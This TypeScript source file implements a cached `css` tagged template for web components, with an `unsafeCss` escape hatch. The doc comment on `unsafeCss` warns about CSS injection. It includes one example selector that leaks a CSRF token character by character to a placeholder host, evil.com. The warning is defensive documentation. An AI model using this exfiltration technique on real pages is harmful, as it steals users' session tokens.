import { DEV } from '../../../../dev/flag.js';
import { ElementStyles } from '../../../element-styles.js';
import { provideElementStyles } from '../../../element-styles-slot.js';
import { CSSResult } from './css-result.js';

export { CSSResult, flattenCSSResults, flattenCSSText, hostSelectorsToScope, type CSSResultGroup } from './css-result.js';

// Importing `css` is what pulls the styling code in: `UIElement` only reaches it through this slot, so an element
// without `static styles` never bundles it.
provideElementStyles(ElementStyles);

// A tiny `css` tagged template: lets stylesheets be written as
// `css\`...\`` literals, cached/shared as `CSSStyleSheet` objects, and adopted onto a shadow
// root via `adoptedStyleSheets` (see `UIElement`'s `static styles`) instead of being re-parsed
// from a `<style>` tag on every render.
//
// Usage:
//
//   const buttonStyles = css`button { color: red; }`;
//
//   @tag('my-button')
//   class MyButton extends UIElement {
//     static override shadowRootOptions = { mode: 'open' } as const;
//     static override styles = buttonStyles; // or [sharedStyles, buttonStyles]
//   }
//
// `css` values can be composed/nested like `t`:
//
//   const base = css`:host { display: block; }`;
//   const theme = css`${base} button { color: var(--accent); }`;
//
// Each distinct literal's `CSSStyleSheet` is constructed once and cached (keyed by the literal's
// `strings` identity, same trick as `html/index.ts`), then shared by reference across every component
// instance/class that uses it - cheap to "apply" (just pushes onto `adoptedStyleSheets`), and a
// single edit to the sheet (rare; not something this module does) would apply everywhere at once.

const cssResultCache = new WeakMap<TemplateStringsArray, CSSResult>();

/**
 * Tags a template literal as CSS. Interpolated values must themselves be `CSSResult`s (from
 * `css` or `unsafeCss`) or plain numbers - arbitrary strings are rejected to avoid accidentally
 * splicing untrusted/dynamic text into a stylesheet (a standard guard). Use
 * `unsafeCss()` to explicitly opt out of that check:
 * ```ts
 * css`button { color: ${unsafeCss(userColor)}; }`
 * ```
 *
 * Note: values can contains CSSResult which is embedded by composition.
 */
export function css(strings: TemplateStringsArray, ...values: Array<CSSResult | number>): CSSResult {
	const cached = values.length === 0 ? cssResultCache.get(strings) : undefined;
	if (cached) return cached;

	// string + (value + string)*: string + (value + string) + ...
	const cssText = values.reduce<string>(
		(acc, value, i) => acc + cssValueToString(value) + strings[i + 1],
		strings[0],
	);
	const result = new CSSResult(cssText);
	if (values.length === 0) cssResultCache.set(strings, result);
	return result;
}

function cssValueToString(value: CSSResult | number): string {
	if (value instanceof CSSResult) return value.cssText;
	if (typeof value === 'number') return String(value);
	throw new TypeError(DEV ? `Value passed to 'css' must be a 'CSSResult' (from css\`...\`/unsafeCss()) or a number, got: ${String(value)}` : 'css: invalid value');
}

/**
 * Opts a plain string (e.g. loaded at runtime) into being treated as trusted CSS, for use inside `css` literals.
 *
 * UNSAFE: the string is used verbatim, with no validation or escaping. Never pass untrusted
 * input (user data, query params, third-party content). Injected CSS cannot run script, but it can:
 * - spoof or overlay the UI (hide real elements, fake login forms, clickjacking);
 * - exfiltrate page data without JS, e.g. attribute selectors + `url()` leaking a CSRF token
 *   `input[value^="a"] { background: url(https://evil.com/?t=a) }`;
 * - track/fingerprint via `url()`, `@font-face` `unicode-range`, media queries;
 * - degrade or freeze the page (expensive selectors/filters, hiding `body`).
 * For dynamic values prefer CSS custom properties set from validated data (e.g. `/^#[0-9a-f]{6}$/i`).
 */
export function unsafeCss(value: unknown): CSSResult {
	return new CSSResult(String(value));
}
